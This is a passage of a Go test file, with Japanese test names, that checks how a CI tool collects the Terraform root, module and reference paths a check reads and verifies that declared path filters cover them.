		writeFile(t, repo, "usecases/u/reference/main.tf", "module \"r\" {\n  source = \"../../../modules/r\"\n}\n")
		writeFile(t, repo, "modules/r/main.tf", "resource \"aws_s3_bucket\" \"r\" {}\n")
		d, err := egressdecl.Parse(testSSOT + "\n[root.\"env/t\"]\njobs = [\"a.yaml:one\"]\n")
		require.NoError(t, err)
		got, err := pathsInputs(repo, d)
		require.NoError(t, err)
		assert.Contains(t, got, checksdecl.PathInput("env/t/"))
		assert.Contains(t, got, checksdecl.PathInput("modules/m/"))
		assert.Contains(t, got, checksdecl.PathInput("modules/r/"), "reference の root からだけ辿る module も入力にする")
		assert.Contains(t, got, checksdecl.PathInput("usecases/"))
		assert.Contains(t, got, checksdecl.PathInput("scripts/egress/"))
		assert.NotContains(t, got, checksdecl.PathInput("modules/"), "辿らない module の置き場所は入力にしない")
	})

	t.Run("root を辿れなければその誤りを返す", func(t *testing.T) {
		t.Parallel()
		repo := t.TempDir()
		res := "resource \"aws_s3_bucket\" \"b\" {}\n"
		for _, f := range []string{"env/t/main.tf", "env/t/identity/main.tf", "usecases/u/reference/main.tf"} {
			writeFile(t, repo, f, res)
		}
		d, err := egressdecl.Parse(testSSOT + "\n[root.\"env/none\"]\njobs = [\"a.yaml:one\"]\n")
		require.NoError(t, err)
		_, err = pathsInputs(repo, d)
		require.ErrorIs(t, err, egressdecl.ErrNoTerraform)
		assert.Contains(t, err.Error(), "env/none")
	})

	t.Run("reference の root を辿れなければその誤りを返す", func(t *testing.T) {
		t.Parallel()
		repo := t.TempDir()
		res := "resource \"aws_s3_bucket\" \"b\" {}\n"
		writeFile(t, repo, "env/t/main.tf", res)
		writeFile(t, repo, "env/t/identity/main.tf", res)
		writeFile(t, repo, "usecases/u/reference/main.tf", "module \"m\" {\n  source = \"../../../modules/none\"\n}\n")
		d, err := egressdecl.Parse(testSSOT + "\n[root.\"env/t\"]\njobs = [\"a.yaml:one\"]\n")
		require.NoError(t, err)
		_, err = pathsInputs(repo, d)
		require.ErrorIs(t, err, egressdecl.ErrNoTerraform)
		assert.Contains(t, err.Error(), "modules/none")
	})

	t.Run("reference の root が無ければ ErrNoReferenceRoots", func(t *testing.T) {
		t.Parallel()
		repo := t.TempDir()
		writeFile(t, repo, "env/t/main.tf", "resource \"aws_s3_bucket\" \"a\" {}\n")
		writeFile(t, repo, "env/t/identity/main.tf", "resource \"aws_s3_bucket\" \"b\" {}\n")
		d, err := egressdecl.Parse(testSSOT + "\n[root.\"env/t\"]\njobs = [\"a.yaml:one\"]\n")
		require.NoError(t, err)
		_, err = pathsInputs(repo, d)
		require.ErrorIs(t, err, egressdecl.ErrNoReferenceRoots)
	})
}

func Test_checkPaths(t *testing.T) {
	t.Parallel()

	repo := func(t *testing.T, paths string) string {
		t.Helper()
		root := newTestRepo(t, map[string]string{"a.yaml": syncedOne()})
		writeFile(t, root, checksdecl.File, checksJSON(paths))
		return root
	}

	t.Run("paths が読む入力を覆えば nil", func(t *testing.T) {
		t.Parallel()
		require.NoError(t, checkPaths(repo(t, coveringPaths)))
	})

	t.Run("paths が空なら常に走るので nil", func(t *testing.T) {
		t.Parallel()
		require.NoError(t, checkPaths(repo(t, "[]")))
	})

	t.Run("宣言の root を覆わなければ、それを名指して ErrCoverage", func(t *testing.T) {
		t.Parallel()
		err := checkPaths(repo(t, strings.Replace(coveringPaths, `"env/**"`, `"env/t/*.tf"`, 1)))
		require.ErrorIs(t, err, checksdecl.ErrCoverage)
		assert.Contains(t, err.Error(), "読む env/t/identity/ の変化")
	})

	t.Run("reference の木を覆わなければ ErrCoverage", func(t *testing.T) {
		t.Parallel()
		err := checkPaths(repo(t, strings.Replace(coveringPaths, `"usecases/**", `, "", 1)))
		require.ErrorIs(t, err, checksdecl.ErrCoverage)
		assert.Contains(t, err.Error(), "usecases/ の変化")
	})

	t.Run("検査が宣言に無ければ ErrCoverage", func(t *testing.T) {
		t.Parallel()
		root := repo(t, "[]")
		writeFile(t, root, checksdecl.File, `{"checks": [{"name": "other", "workflow": "a.yaml", "paths": [], "scope": "tree", "required": true}]}`)
		require.ErrorIs(t, checkPaths(root), checksdecl.ErrCoverage)
	})

	t.Run("egress の宣言を読めなければエラー", func(t *testing.T) {
		t.Parallel()
		root := repo(t, "[]")
		require.NoError(t, os.Remove(filepath.Join(root, ssotFile)))
		require.ErrorIs(t, checkPaths(root), os.ErrNotExist)
	})
}
